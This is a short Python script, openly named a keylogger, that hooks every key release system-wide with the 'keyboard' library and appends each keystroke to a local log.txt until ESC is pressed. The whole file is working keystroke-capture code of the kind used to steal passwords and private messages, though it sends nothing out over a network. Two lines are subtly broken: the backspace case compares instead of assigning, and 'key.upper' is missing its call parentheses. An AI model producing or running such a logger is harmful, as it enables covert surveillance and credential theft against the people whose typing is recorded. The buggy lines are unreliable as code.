import keyboard

LOG_FILE = "log.txt"

def writeToFile(key):
    with open (LOG_FILE,"a")as file:
        file.write(key)
    

def onKeyPress(event):
    key= event.name
    if len(key)>1:
        if key == "space":
            key = " "
        elif key == "enter":
            key = "\n[Enter]\n"
        elif key == "backspace":
            key == "[BACKSPACE]"
        elif key == "ctrl":
            key = "[CTRL]"
        else:
            key = f"[{key.upper}]"
    writeToFile(key)
    
def startKeylogger():
    print("Keylogger is Running...(Press ESC to stop)")
    keyboard.on_release(callback=onKeyPress)
    keyboard.wait("esc")
    print("Keylogger is stoped")
    
if __name__ == "__main__":
    startKeylogger()